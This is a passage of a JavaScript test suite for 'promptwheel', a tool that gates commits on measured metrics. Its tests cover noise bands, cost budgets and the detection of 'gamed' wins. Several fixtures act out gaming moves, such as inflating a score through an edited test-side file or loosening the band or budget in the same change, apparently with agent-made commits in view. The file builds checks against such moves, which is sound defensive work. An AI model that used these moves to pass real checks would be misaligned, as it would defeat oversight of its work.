// Dep-free test suite (node:test). Run: npm test  (or: node --test)
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { mkdtempSync, writeFileSync, readFileSync, rmSync, existsSync, mkdirSync, utimesSync, symlinkSync, unlinkSync, lstatSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { detectTestCmd, extract, evaluate, median, spread, renderMarkdown, isNonSource, evaluatorMatcher, gain, judgeGaming, verdictFingerprint,
  allowFromComments, check, verdictExitCode, conformsToContract, VERDICTS, METRIC_STATUSES, DIRECTIONS, CONTRACT_VERSION, deriveVerdict, applyBudgets, testsIn, testsTakenOut, foldOutcomes, betaMean, scoreKey } from '../bin/promptwheel.mjs';
import { createHash } from 'node:crypto';
import { realpathSync, chmodSync, readdirSync } from 'node:fs';

const ENGINE = join(dirname(fileURLToPath(import.meta.url)), '..', 'bin', 'promptwheel.mjs');
// every temp repo this file makes, and every clean copy the engine makes for them, goes under one folder that is
// removed at exit: a run used to leave about 19 folders in the system temp folder
const TMP_ROOT = mkdtempSync(join(tmpdir(), 'pw-suite-'));
process.env.TMPDIR = TMP_ROOT;
// The suite gives the same answer whoever runs it. PROMPTWHEEL_NO_ALLOW_TRAILER is the engine's own switch (Sawbuck sets
// it for a check on a commit an agent made); left in place it would switch off the very thing six tests below are about.
// The engine no longer hands it to a command it measures, and this file does not take it from whoever started it.
delete process.env.PROMPTWHEEL_NO_ALLOW_TRAILER;
process.on('exit', () => rmSync(TMP_ROOT, { recursive: true, force: true }));

// ---------------------------------------------------------------- unit: extract
test('extract: number = last number in output', () => assert.equal(extract('errors 3, then 7\n', 0), 7));
test('extract: exit code → 1/0', () => { assert.equal(extract('x', 0, 'exit'), 1); assert.equal(extract('x', 2, 'exit'), 0); });
test('extract: lines counts non-empty lines', () => assert.equal(extract('a\n\nb\n', 0, 'lines'), 2));
test('extract: regex first capture', () => assert.equal(extract('coverage: 88%', 0, { regex: 'coverage: (\\d+)' }), 88));
test('extract: regex capture wins over last-number fallback', () =>
  assert.equal(extract('coverage: 88% of 200 lines', 0, { regex: 'coverage: (\\d+)' }), 88));
test('extract: null when no number', () => assert.equal(extract('nothing here', 0), null));

// ------------------------------------------------------------ unit: median/spread
test('median: odd and even', () => { assert.equal(median([3, 1, 2]), 2); assert.equal(median([1, 2, 3, 4]), 2.5); });
test('median: empty → null', () => assert.equal(median([]), null));
test('spread: max - min', () => { assert.equal(spread([5, 2, 9]), 7); assert.equal(spread([]), 0); });

// ------------------------------------------------- unit: a cost paid for by a gain (`budget`, 0.8.14)
// A guard is a wall. A loop that runs with no person needs a rate too: this much gain buys this much cost, no more.
const bScore = (delta, over = {}) => ({ name: 'score', direction: 'up', guard: true, before: 0.8, after: +(0.8 + delta).toFixed(4), delta, status: delta > 0 ? 'improved' : 'unchanged', ok: true, ...over });
const bTokens = (before, after) => ({ name: 'tokens', direction: 'down', guard: true, before, after, delta: after - before, status: after > before ? 'regressed' : 'unchanged', ok: !(after > before) });
const bDefs = [{ name: 'score', direction: 'up', guard: true }, { name: 'tokens', direction: 'down', guard: true, budget: { gain: 'score', base: 0.10, rate: 44.5 } }];
test('budget: a cost that rose within base + rate x gain is paid for, and says by what', () => {
  const [, t] = applyBudgets([bScore(0.02), bTokens(100, 140)], bDefs);   // +40% against 0.10 + 44.5 * 0.02 = 99%
  assert.equal(t.ok, true); assert.equal(t.status, 'regressed'); assert.deepEqual(t.paid, { gain: 'score', share: 0.4, allowed: 0.99 });
  assert.equal(deriveVerdict([bScore(0.02), t]), 'pass');
});
test('budget: over the budget stays a failure and says by how much', () => {
  const [, t] = applyBudgets([bScore(0.02), bTokens(100, 300)], bDefs);   // +200% against 99%
  assert.equal(t.ok, false); assert.deepEqual(t.overBudget, { gain: 'score', share: 2, allowed: 0.99 }); assert.equal(t.paid, undefined);
  assert.equal(deriveVerdict([bScore(0.02), t]), 'fail');
});
test('budget: with no trusted gain the wall stands, whatever the base', () => {
  for (const s of [bScore(0), bScore(0.02, { status: 'inconclusive' })]) { const [, t] = applyBudgets([s, bTokens(100, 101)], bDefs); assert.equal(t.ok, false); assert.equal(t.paid, undefined); }
});
test('budget: a gain that was gamed, or could not be proved, pays for nothing', () => {
  for (const over of [{ gamed: true }, { unprovable: true }]) { const [, t] = applyBudgets([bScore(0.02, over), bTokens(100, 140)], bDefs); assert.equal(t.ok, false); assert.equal(t.paid, undefined); }
});
test('budget: a cost that started at zero has no share to measure, an unknown gain is inert, and a metric with no budget is untouched', () => {
  assert.equal(applyBudgets([bScore(0.02), bTokens(0, 40)], bDefs)[1].ok, false);
  assert.equal(applyBudgets([bScore(0.02), bTokens(100, 140)], [bDefs[0], { ...bDefs[1], budget: { gain: 'nope', base: 9, rate: 9 } }])[1].ok, false);
  assert.equal(applyBudgets([bScore(0.02), bTokens(100, 140)], [bDefs[0], { name: 'tokens', direction: 'down', guard: true }])[1].ok, false);
  assert.equal(applyBudgets([bScore(0.02), bTokens(100, 90)], bDefs)[1].paid, undefined, 'a cost that fell needs no paying');
});
// the whole engine on a small repo: the score and the cost both come from source files, so the win is earned in the source
function budgetRepo() {
  const d = mkdtempSync(join(TMP_ROOT, 'budget-')); const g = (...a) => execFileSync('git', a, { cwd: d, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'], env: { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_AUTHOR_NAME: 'a', GIT_AUTHOR_EMAIL: 'a@b.c', GIT_COMMITTER_NAME: 'a', GIT_COMMITTER_EMAIL: 'a@b.c' } });
  // the commands name the measure (measure.js, which no change here edits); the numbers live in a source file, as a real score lives in the code
  mkdirSync(join(d, 'src')); const put = (score, tokens) => writeFileSync(join(d, 'src/values.js'), `module.exports = { score: ${score}, tokens: ${tokens} }\n`);
  writeFileSync(join(d, 'measure.js'), "console.log(require('./src/values.js')[process.argv[2]])\n");
  const cfg = (budget) => writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ metrics: [
    { name: 'score', cmd: 'node measure.js score', extract: 'number', direction: 'up', guard: true },
    { name: 'tokens', cmd: 'node measure.js tokens', extract: 'number', direction: 'down', guard: true, ...(budget ? { budget } : {}) }] }, null, 2));
  put(80, 100); cfg({ gain: 'score', base: 0.10, rate: 0.2 }); g('init', '-q'); g('add', '-A'); g('commit', '-qm', 'base');
  const run = () => { const r = spawnSync(process.execPath, [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--json'], { cwd: d, encoding: 'utf8' }); let j = null; try { j = JSON.parse(r.stdout); } catch {} return { code: r.status, j }; };
  return { d, g, put, cfg, run };
}
test('budget, end to end: a gain of 2 with rate 0.2 buys a cost rise of up to 50%; 40% passes and names what paid, 80% fails', () => {
  const a = budgetRepo(); a.put(82, 140); a.g('commit', '-qam', 'better and dearer');
  const ok = a.run(); assert.equal(ok.code, 0, JSON.stringify(ok.j && ok.j.metrics)); assert.equal(ok.j.verdict, 'pass');
  const t = ok.j.metrics.find((x) => x.name === 'tokens'); assert.equal(t.status, 'regressed'); assert.equal(t.ok, true); assert.equal(t.paid.gain, 'score'); assert.equal(conformsToContract(ok.j).ok, true);
  const b = budgetRepo(); b.put(82, 180); b.g('commit', '-qam', 'better and far dearer');
  const no = b.run(); assert.equal(no.code, 1); assert.equal(no.j.verdict, 'fail'); assert.ok(no.j.metrics.find((x) => x.name === 'tokens').overBudget);
});
test('budget, end to end: a change cannot write itself a budget (the gate as it was at the base decides)', () => {
  const a = budgetRepo(); a.cfg(null); a.g('commit', '-qam', 'no budget yet');
  a.put(82, 140); a.cfg({ gain: 'score', base: 5, rate: 5 }); a.g('commit', '-qam', 'dearer, with a budget written in the same change');
  const r = a.run(); assert.notEqual(r.code, 0, 'a budget added in the change that needs it does not let it through'); assert.notEqual(r.j.verdict, 'pass');
});
test('budget, end to end: a change cannot loosen the budget it runs under (a budget is part of the guard)', () => {
  const a = budgetRepo(); a.put(82, 400); a.cfg({ gain: 'score', base: 5, rate: 5 }); a.g('commit', '-qam', 'four times the cost, and a looser budget in the same change');
  const r = a.run(); assert.notEqual(r.code, 0); assert.notEqual(r.j.verdict, 'pass', 'judged by the budget as it was at the base: 300% against 50%');
});

// ---- calibrate: the band a metric needs, measured, so nobody has to guess the number. It runs the metric N times at one
// commit and asks how far apart two medians of `repeat` runs land when nothing changed. The band is the gap that 95
// of 100 such pairs stay inside. The pairs are drawn with a fixed seed, so the same runs give the same band.
const lib = await import('../bin/promptwheel.mjs');
test('noiseBand: a number that holds still needs no band; two values a coin apart need the whole gap at one run a side; under two readings there is no answer', () => {
  assert.equal(lib.noiseBand([7, 7, 7, 7], 3), 0);
  assert.equal(lib.noiseBand([0, 10], 1), 10);
  assert.equal(lib.noiseBand([5], 1), null); assert.equal(lib.noiseBand([null, 'x', NaN], 1), null);
  assert.equal(lib.noiseBand([3, 9, 4, 8, 5], 2), lib.noiseBand([3, 9, 4, 8, 5], 2), 'the same runs give the same band');
});
test('noiseBand: more runs a side narrow the band, where the widest gap between repeats grows', () => {
  // 40 readings of one number with jitter, made here from a fixed seed so the test reads the same every time
  let a = 7; const rnd = () => { a = (a * 1103515245 + 12345) % 2147483648; return a / 2147483648; };
  const xs = Array.from({ length: 40 }, () => +(100 + (rnd() + rnd() + rnd() + rnd() - 2) * 10).toFixed(3));
  const b1 = lib.noiseBand(xs, 1), b3 = lib.noiseBand(xs, 3), b8 = lib.noiseBand(xs, 8);
  assert.ok(b1 > b3 && b3 > b8 && b8 > 0, `${b1} > ${b3} > ${b8} > 0`);
});
test('calibrate: runs each metric a band applies to at one commit, gives the band for the repeat count, and writes nothing', () => {
  const asked = join(mkdtempSync(join(tmpdir(), 'pw-cal-')), 'n');
  const d = repoWith({
    'promptwheel.config.json': JSON.stringify({ linkNodeModules: false, repeat: 2, metrics: [
      { name: 'score', cmd: 'node measure.mjs', extract: 'number', direction: 'up', guard: true },
      { name: 'tests_pass', cmd: 'true', extract: 'exit', direction: 'pass', guard: true },
      { name: 'pins', cmd: 'echo 3', extract: 'number', direction: 'down', exact: true, guard: true }] }),
    // a scorer that walks through four values, counted in a file outside the repo
    'measure.mjs': `import { readFileSync, writeFileSync, existsSync } from 'node:fs';\nconst f = ${JSON.stringify(asked)};\nconst n = existsSync(f) ? Number(readFileSync(f, 'utf8')) : 0;\nwriteFileSync(f, String(n + 1));\nconsole.log([10, 12, 11, 13][n % 4]);\n`,
  });
  const before = readFileSync(join(d, 'promptwheel.config.json'), 'utf8');
  const c = lib.calibrate({ repo: d, runs: 8 });
  assert.equal(c.runs, 8); assert.equal(c.repeat, 2, 'the repeat count the contract sets');
  assert.deepEqual(c.metrics.map((x) => x.name), ['score'], 'a pass or fail metric and an exact one take no band');
  const want = lib.noiseBand([10, 12, 11, 13, 10, 12, 11, 13], 2);
  assert.deepEqual(c.metrics[0], { name: 'score', runs: 8, median: 11.5, spread: 3, noise: want });
  assert.ok(want > 0 && want <= 3, String(want));
  const cli = pw(d, ['calibrate', '--runs', '8', '--json']);
  assert.equal(cli.code, 0, cli.out); assert.deepEqual(JSON.parse(cli.out).metrics, c.metrics, 'the command prints what the library returns');
  const plain = pw(d, ['calibrate', '--runs', '8', '--repeat', '1', '--metric', 'score']);
  assert.equal(plain.code, 0, plain.out); assert.match(plain.out, new RegExp(`"noise": ${String(lib.noiseBand([10, 12, 11, 13, 10, 12, 11, 13], 1)).replace('.', '\\.')}`));
  assert.equal(readFileSync(join(d, 'promptwheel.config.json'), 'utf8'), before, 'the contract is not edited');
  assert.equal(execFileSync('git', ['status', '--porcelain'], { cwd: d, encoding: 'utf8' }), '', 'and nothing else is written in the repo');
  for (const argv of [['calibrate', '--metric', 'nope'], ['calibrate', '--metric', 'tests_pass'], ['calibrate', '--runs', '3'], ['calibrate', '--runs'], ['calibrate', '--bogus']]) {
    const r = pw(d, argv); assert.equal(r.code, 64, `${argv.join(' ')} -> ${r.out}`); assert.doesNotMatch(r.out, /at .*promptwheel\.mjs:\d+/, 'no stack trace');
  }
  rmSync(d, { recursive: true, force: true }); rmSync(dirname(asked), { recursive: true, force: true });
});

// the same small repo with one score, and a band the contract declares for it
function bandRepo(noise) {
  const d = mkdtempSync(join(TMP_ROOT, 'band-')); const g = (...a) => execFileSync('git', a, { cwd: d, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'], env: { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_AUTHOR_NAME: 'a', GIT_AUTHOR_EMAIL: 'a@b.c', GIT_COMMITTER_NAME: 'a', GIT_COMMITTER_EMAIL: 'a@b.c' } });
  mkdirSync(join(d, 'src')); const put = (score) => writeFileSync(join(d, 'src/values.js'), `module.exports = { score: ${score} }\n`);
  writeFileSync(join(d, 'measure.js'), "console.log(require('./src/values.js')[process.argv[2]])\n");
  const cfg = (band) => writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ metrics: [{ name: 'score', cmd: 'node measure.js score', extract: 'number', direction: 'up', guard: true, ...(band === undefined ? {} : { noise: band }) }] }, null, 2));
  put(80); cfg(noise); g('init', '-q'); g('add', '-A'); g('commit', '-qm', 'base');
  const run = () => { const r = spawnSync(process.execPath, [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--json'], { cwd: d, encoding: 'utf8' }); let j = null; try { j = JSON.parse(r.stdout); } catch {} return { code: r.status, j, score: j && j.metrics.find((x) => x.name === 'score') }; };
  return { d, g, put, cfg, run };
}
test('a declared band, end to end: with one run a side a move inside the band is not a win and not a failure; a move past it is', () => {
  const a = bandRepo(2); a.put(81); a.g('commit', '-qam', 'one point up, inside a band of two');
  let r = a.run(); assert.equal(r.code, 0); assert.equal(r.score.status, 'inconclusive'); assert.equal(r.score.noise, 2); assert.equal(conformsToContract(r.j).ok, true);
  a.put(79.5); a.g('commit', '-qam', 'a point and a half down, still inside');
  r = a.run(); assert.equal(r.code, 0, 'a guard does not fail inside the band'); assert.equal(r.score.status, 'inconclusive');
  a.put(85); a.g('commit', '-qam', 'well past the band');
  r = a.run(); assert.equal(r.code, 0); assert.equal(r.score.status, 'improved');
  a.put(80); a.g('commit', '-qam', 'well below it');
  r = a.run(); assert.equal(r.code, 1); assert.equal(r.score.status, 'regressed');
});
test('a declared band, end to end: a change cannot widen the band it is judged by to hide a fall', () => {
  const a = bandRepo(2); a.put(75); a.cfg(50); a.g('commit', '-qam', 'five points down, and a band of fifty written in the same change');
  const r = a.run(); assert.notEqual(r.code, 0); assert.notEqual(r.j.verdict, 'pass'); assert.equal(r.score.status, 'regressed', 'judged by the band as it was at the base');
  assert.equal(r.score.noise, 2); assert.equal(r.j.gate.changed, true, 'and the report says the gate was edited');
});
test('a declared band, end to end: a change cannot narrow the band, or drop it, to turn a wobble into a win', () => {
  for (const band of [0, undefined]) {
    const a = bandRepo(2); a.put(81); a.cfg(band); a.g('commit', '-qam', 'one point up, and the band taken away in the same change');
    const r = a.run(); assert.equal(r.score.status, 'inconclusive', `band ${band}: still judged by the band of two`); assert.equal(r.score.noise, 2);
  }
});
test('a declared band, end to end: a band added to a metric counts from the next change on, and a new metric brings its own', () => {
  const a = bandRepo(undefined); a.put(75); a.cfg(50); a.g('commit', '-qam', 'five points down, with a first band of fifty in the same change');
  let r = a.run(); assert.equal(r.code, 1, 'the base declared no band, so the fall is read as before'); assert.equal(r.score.status, 'regressed');
  a.put(74); a.g('commit', '-qam', 'the next change is judged by the band the last one left');
  r = a.run(); assert.equal(r.code, 0); assert.equal(r.score.status, 'inconclusive'); assert.equal(r.score.noise, 50);
  const b = bandRepo(2);
  writeFileSync(join(b.d, 'src/values.js'), 'module.exports = { score: 80, speed: 10 }\n');
  writeFileSync(join(b.d, 'promptwheel.config.json'), JSON.stringify({ metrics: [
    { name: 'score', cmd: 'node measure.js score', extract: 'number', direction: 'up', guard: true, noise: 2 },
    { name: 'speed', cmd: 'node measure.js speed', extract: 'number', direction: 'up', guard: true, noise: 3 }] }, null, 2));
  b.g('commit', '-qam', 'a second metric, new in this change, with its own band');
  r = b.run(); assert.equal(r.code, 0); assert.equal(r.j.metrics.find((x) => x.name === 'speed').adopted, true);
  writeFileSync(join(b.d, 'src/values.js'), 'module.exports = { score: 80, speed: 8 }\n'); b.g('commit', '-qam', 'two down, inside its band of three');
  r = b.run(); assert.equal(r.code, 0); assert.equal(r.j.metrics.find((x) => x.name === 'speed').status, 'inconclusive');
});
test('a declared band, end to end: a contract with no band keeps the gate fingerprint it had, and a band is part of the fingerprint', () => {
  const a = bandRepo(undefined); a.put(81); a.g('commit', '-qam', 'a change');
  const plain = a.run().j.gate.fingerprint.head;
  const b = bandRepo(2); b.put(81); b.g('commit', '-qam', 'a change');
  const withBand = b.run().j.gate.fingerprint.head;
  assert.equal(plain, '64db2d70617e9d51', 'the fingerprint the published 0.8.15 gives the same contract');
  assert.notEqual(withBand, plain);
});

// The band and the second measurement (lead S22, found by the framework session on 2026-11-21). When a change moves a
// goalpost, every win is measured again with the source edits alone. That second reading was read without the band:
// on a scorer with jitter, an honest win beside an edited test read gamed whenever the re-run rolled low. The score
// here is the source's value plus a bonus kept in a test-side file, so the second reading is known to the digit.
function bonusRepo(opts = {}) {
  const bonusFile = opts.bonusFile || 'test/bonus.json';
  const d = mkdtempSync(join(TMP_ROOT, 'band2-')); const g = (...a) => execFileSync('git', a, { cwd: d, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'], env: { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_AUTHOR_NAME: 'a', GIT_AUTHOR_EMAIL: 'a@b.c', GIT_COMMITTER_NAME: 'a', GIT_COMMITTER_EMAIL: 'a@b.c' } });
  mkdirSync(join(d, 'src')); mkdirSync(join(d, dirname(bonusFile)), { recursive: true });
  const put = (score, bonus) => { writeFileSync(join(d, 'src/values.js'), `module.exports = { score: ${score} }\n`); writeFileSync(join(d, bonusFile), JSON.stringify({ bonus }) + '\n'); };
  writeFileSync(join(d, 'measure.js'), `console.log(require('./src/values.js').score + require('./${bonusFile}').bonus)\n`);
  // the contract: `top` is spread at the top level, `metric` over the one metric; called again, it is the change's edit
  const cfg = (over = {}) => { const { noise, threshold, evaluatorPaths, top = {}, metric = {} } = { ...opts, ...over };
    writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ ...top, ...(evaluatorPaths ? { evaluatorPaths } : {}), metrics: [{ name: 'score', cmd: 'node measure.js', extract: 'number', direction: 'up', guard: true, ...(noise === undefined ? {} : { noise }), ...(threshold === undefined ? {} : { gamingThreshold: threshold }), ...metric }] }, null, 2)); };
  cfg(); put(80, 0); g('init', '-q'); g('add', '-A'); g('commit', '-qm', 'base');
  const run = () => { const r = spawnSync(process.execPath, [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD', '--json'], { cwd: d, encoding: 'utf8' }); let j = null; try { j = JSON.parse(r.stdout); } catch {} return { code: r.status, j, score: j && j.metrics.find((x) => x.name === 'score') }; };
  const human = () => spawnSync(process.execPath, [ENGINE, 'run', '--base', 'HEAD~1', '--head', 'HEAD'], { cwd: d, encoding: 'utf8' }).stdout;
  return { d, g, put, cfg, run, human };
}
test('the band and the second measurement: a win whose source-only reading is inside the band of both the base and the full change is not called gamed, and is not counted as a win', () => {
  const a = bonusRepo({ noise: 3 }); a.put(81.5, 2.5); a.g('commit', '-qam', 'four up in all, past a band of three: a point and a half from the source, the rest beside an edited test file');
  const r = a.run();
  assert.equal(r.score.before, 80); assert.equal(r.score.after, 84); assert.equal(r.score.sourceOnly, 81.5, 'the second reading: the source edit alone');
  assert.equal(r.j.verdict, 'pass', 'two readings a band apart cannot be told from the wobble, so nothing is called gamed'); assert.equal(r.code, 0);
  assert.equal(r.score.gamed, false); assert.equal(r.score.status, 'inconclusive', 'and nothing is called a win: the source alone did not move the number past the band');
  assert.equal(r.score.confidence, 'low'); assert.match(r.score.gamingReason, /inside the noise band \(3\) of both the base and the full change/);
  assert.equal(conformsToContract(r.j).ok, true, conformsToContract(r.j).errors.join('; '));
  assert.deepEqual(r.j.gate.goalposts, ['test/bonus.json'], 'the test-side file that moved is still named');
  assert.match(a.human(), /not counted as a win: the source-only reading \(81\.5\) is inside the noise band/, 'and the plain report says why the number that moved is not a win');
  rmSync(a.d, { recursive: true, force: true });
});
test('the band and the second measurement: when the source alone clears the band and only the part that did not survive is inside it, the win stands', () => {
  const a = bonusRepo({ noise: 3, threshold: 0.9 }); a.put(87, 2.5); a.g('commit', '-qam', 'nine and a half up: seven from the source, two and a half beside an edited test file');
  const r = a.run();
  assert.equal(r.score.sourceOnly, 87); assert.equal(r.score.retained, 0.737, 'under the threshold of 0.9 the contract sets');
  assert.equal(r.j.verdict, 'pass'); assert.equal(r.score.gamed, false); assert.equal(r.score.status, 'improved');
  assert.match(r.score.gamingReason, /74% of the gain survives source-only, and the part that did not \(2\.5\) is inside the noise band \(3\)/);
  rmSync(a.d, { recursive: true, force: true });
});
test('the band and the second measurement: a part that did not survive and is wider than the band is gamed as before, and with no band nothing changes', () => {
  const a = bonusRepo({ noise: 3 }); a.put(81, 9); a.g('commit', '-qam', 'ten up: one from the source, nine beside an edited test file');
  let r = a.run(); assert.equal(r.j.verdict, 'gamed'); assert.equal(r.code, 2); assert.equal(r.score.gamed, true); assert.equal(r.score.retained, 0.1); assert.equal(r.score.status, 'improved');
  const b = bonusRepo({}); b.put(81.5, 2.5); b.g('commit', '-qam', 'the first case again, on a contract that declares no band');
  r = b.run(); assert.equal(r.j.verdict, 'gamed', 'one run a side and no declared band: the number is taken to hold still, as before'); assert.equal(r.score.retained, 0.375);
  for (const x of [a, b]) rmSync(x.d, { recursive: true, force: true });
});
test('the band and the second measurement: a win beside an edit to a declared goalpost file is gamed by declaration, inside the band or not', () => {
  const a = bonusRepo({ noise: 3, bonusFile: 'limits.json', evaluatorPaths: ['limits.json'] }); a.put(81.5, 2.5); a.g('commit', '-qam', 'the first case again, and the file beside it is one the contract names as a goalpost');
  const r = a.run(); assert.equal(r.j.verdict, 'gamed'); assert.equal(r.code, 2); assert.equal(r.score.gamed, true); assert.equal(r.score.status, 'improved');
  assert.match(r.score.gamingReason, /a declared evaluatorPath gate file changed in this diff \(limits\.json\)/);
  rmSync(a.d, { recursive: true, force: true });
});

// -------------------------------------------------------------- unit: evaluate
const m = (over = {}) => ({ direction: 'down', guard: true, extract: 'number', ...over });

test('evaluate: improvement beyond noise → improved/medium/ok', () => {
  const ev = evaluate(m(), [10, 11], [4, 5], 2);
  assert.equal(ev.status, 'improved'); assert.equal(ev.ok, true); assert.equal(ev.confidence, 'medium');
});
test('evaluate: zero observed noise → high confidence', () => {
  const ev = evaluate(m(), [10, 10], [5, 5], 2);
  assert.equal(ev.status, 'improved'); assert.equal(ev.confidence, 'high');
});
test('evaluate: guarded regression beyond noise → fails (ok=false)', () => {
  const ev = evaluate(m(), [5, 5], [9, 9], 2);
  assert.equal(ev.status, 'regressed'); assert.equal(ev.ok, false);
});
test('evaluate: delta inside noise band → inconclusive, never fails a guard', () => {
  const ev = evaluate(m(), [200, 210], [205, 215], 2); // delta 5 ≤ noise 10
  assert.equal(ev.status, 'inconclusive'); assert.equal(ev.ok, true); assert.equal(ev.confidence, 'low');
});
test('evaluate: single read → unverified (noise unknown)', () => {
  assert.equal(evaluate(m({ guard: false }), [5], [4], 1).confidence, 'unverified');
});
test('evaluate: deterministic extract → high even on a single read', () => {
  assert.equal(evaluate(m({ extract: 'exit' }), [1], [1], 1).confidence, 'high');
});

// ---- a noise band the contract declares. The measured band is the widest gap between repeats. That gap grows with
// more repeats, so on a scorer with jitter more repeats hid a real gain: one of three standard deviations was seen in
// 761 of 1,000 runs at 3 repeats, 289 of 500 at 5 and 196 of 500 at 8. With one run a side there was no band at all:
// a change that moved nothing read improved 496 times and regressed 504 times in 1,000 (noise-band bench, 2026-11-21).
// A band written on the metric is one number in the metric's own units. A difference inside it is not called.
const banded = (over = {}) => ({ direction: 'up', guard: true, extract: 'number', noise: 0.5, ...over });
test('evaluate: a declared band holds at a single read: inside it is inconclusive and never fails a guard, outside it is trusted', () => {
  const inside = evaluate(banded(), [10], [10.3], 1);
  assert.equal(inside.status, 'inconclusive'); assert.equal(inside.ok, true); assert.equal(inside.confidence, 'low'); assert.equal(inside.noise, 0.5); assert.equal(inside.spread, 0);
  const dip = evaluate(banded(), [10], [9.6], 1); assert.equal(dip.status, 'inconclusive'); assert.equal(dip.ok, true, 'a guard does not fail inside the band');
  const won = evaluate(banded(), [10], [11], 1); assert.equal(won.status, 'improved'); assert.equal(won.confidence, 'medium');
  const lost = evaluate(banded(), [10], [9], 1); assert.equal(lost.status, 'regressed'); assert.equal(lost.ok, false);
  assert.equal(evaluate(banded(), [10], [10.5], 1).status, 'inconclusive', 'the edge of the band is inside it, as with the measured band');
});
test('evaluate: with a declared band more repeats do not widen it: the band stands, and the widest gap between repeats is reported beside it', () => {
  const ev = evaluate(banded(), [10, 12, 14], [13, 15, 11], 3);   // medians 12 and 13; the widest gap between repeats is 4
  assert.equal(ev.status, 'improved'); assert.equal(ev.noise, 0.5); assert.equal(ev.spread, 4);
  const plain = evaluate(banded({ noise: undefined }), [10, 12, 14], [13, 15, 11], 3);
  assert.equal(plain.status, 'inconclusive', 'with no declared band the widest gap is the band, as before'); assert.equal(plain.noise, 4);
  assert.equal('spread' in plain, false, 'and no spread is reported apart from it');
});
test('evaluate: a declared band is not read on a pass or fail metric or an exact one; a band that is not a number of zero or more is no band; zero says the number holds still', () => {
  assert.equal(evaluate({ direction: 'pass', guard: true, extract: 'exit', noise: 5 }, [1], [0], 1).status, 'regressed');
  assert.equal(evaluate({ direction: 'down', guard: true, exact: true, noise: 5 }, [3], [4], 1).status, 'regressed');
  for (const no of [-1, NaN, '0.5', null, Infinity]) assert.equal(evaluate(banded({ noise: no }), [10], [10.3], 1).status, 'improved', String(no));
  const still = evaluate(banded({ noise: 0 }), [10], [10.3], 1); assert.equal(still.status, 'improved'); assert.equal(still.confidence, 'high');
});
test('evaluate: non-guard informational metric never fails', () => {
  assert.equal(evaluate(m({ guard: false }), [5, 5], [9, 9], 2).ok, true);
});
test('evaluate: one missing side → unmeasurable, never regressed', () => {
  const ev = evaluate(m(), [], [5, 5], 2);
  assert.equal(ev.status, 'unmeasurable'); assert.equal(ev.delta, null);
});

// ------------------------------------------------------------- unit: renderMarkdown
test('renderMarkdown: includes verdict, metric, delta', () => {
  const md = renderMarkdown({ base: 'a', head: 'b', mode: 'refs', repeat: 1, verdict: 'pass',
    metrics: [{ name: 'todos', guard: true, before: 4, after: 2, delta: -2, status: 'improved', confidence: 'high' }] });
  assert.match(md, /PASS/); assert.match(md, /todos/); assert.match(md, /-2/);
});

test('renderMarkdown: with more than one thing to accept, the comment to copy names each, and a reason that named too few says what was not let through', () => {
  const base = { base: 'a', head: 'b', mode: 'refs', repeat: 1, verdict: 'fail',
    metrics: [{ name: 'dependency_entries', guard: true, before: 1, after: 2, delta: 1, status: 'regressed', confidence: 'high', ok: false, allowable: true }],
    explained: [{ metric: 'dependency_entries', noted: false, what: 'a new dependency', allowable: true }] };
  assert.match(renderMarkdown({ ...base, allowable: ['dependency_entries'] }), /who did not open this PR comments `sawbuck-allow: <their reason>` on it/, 'one thing: no name needed');
  const two = renderMarkdown({ ...base, allowable: ['dependency_entries', 'mandate:lock-frozen'], allowed: { reason: 'dependency_entries: needed', cleared: ['dependency_entries'] } });
  assert.match(two, /who did not open this PR comments `sawbuck-allow: dependency_entries, lock-frozen: <their reason>` on it/);
  assert.match(two, /\*\*Allowed:\*\* `dependency_entries`/); assert.match(two, /\*\*Not let through:\*\* `mandate:lock-frozen`/);
  const none = renderMarkdown({ ...base, allowable: ['dependency_entries', 'mandate:lock-frozen'], allowed: { reason: 'looks fine', cleared: [] } });
  assert.doesNotMatch(none, /\*\*Allowed:\*\*/); assert.match(none, /\*\*Not let through:\*\* `dependency_entries`, `mandate:lock-frozen`/);
});

// ------------------------------------------------------------- integration helpers
function tmpRepo(metrics) {
  const d = mkdtempSync(join(tmpdir(), 'pw-test-'));
  const g = (a) => execFileSync('git', a, { cwd: d });
  g(['init', '-q']); g(['config', 'user.email', 't@t']); g(['config', 'user.name', 't']);
  writeFileSync(join(d, '.gitignore'), '.promptwheel/\n');
  writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, metrics }));
  return d;
}
const rev = (d, r = 'HEAD') => execFileSync('git', ['rev-parse', r], { cwd: d, encoding: 'utf8' }).trim();
const commitAll = (d, msg) => { execFileSync('git', ['add', '-A'], { cwd: d }); execFileSync('git', ['commit', '-qm', msg], { cwd: d }); };
function pw(d, args) {
  try { return { out: execFileSync('node', [ENGINE, ...args], { cwd: d, encoding: 'utf8' }), code: 0 }; }
  catch (e) { return { out: `${e.stdout || ''}${e.stderr || ''}`, code: e.status }; }
}
const TODOS = { name: 'todos', cmd: 'grep -rn TODO . --include=*.js 2>/dev/null | wc -l', extract: 'number', direction: 'down', guard: true };

// -------------------------------------------------------- integration: run pass/fail
test('run: passes on improvement (exit 0), fails on guarded regression (exit 1)', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'a\nb\n'); commitAll(d, 'improve');
  let r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
  assert.equal(r.code, 0); assert.match(r.out, /improved/);
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\nc // TODO\n'); commitAll(d, 'regress');
  r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']);
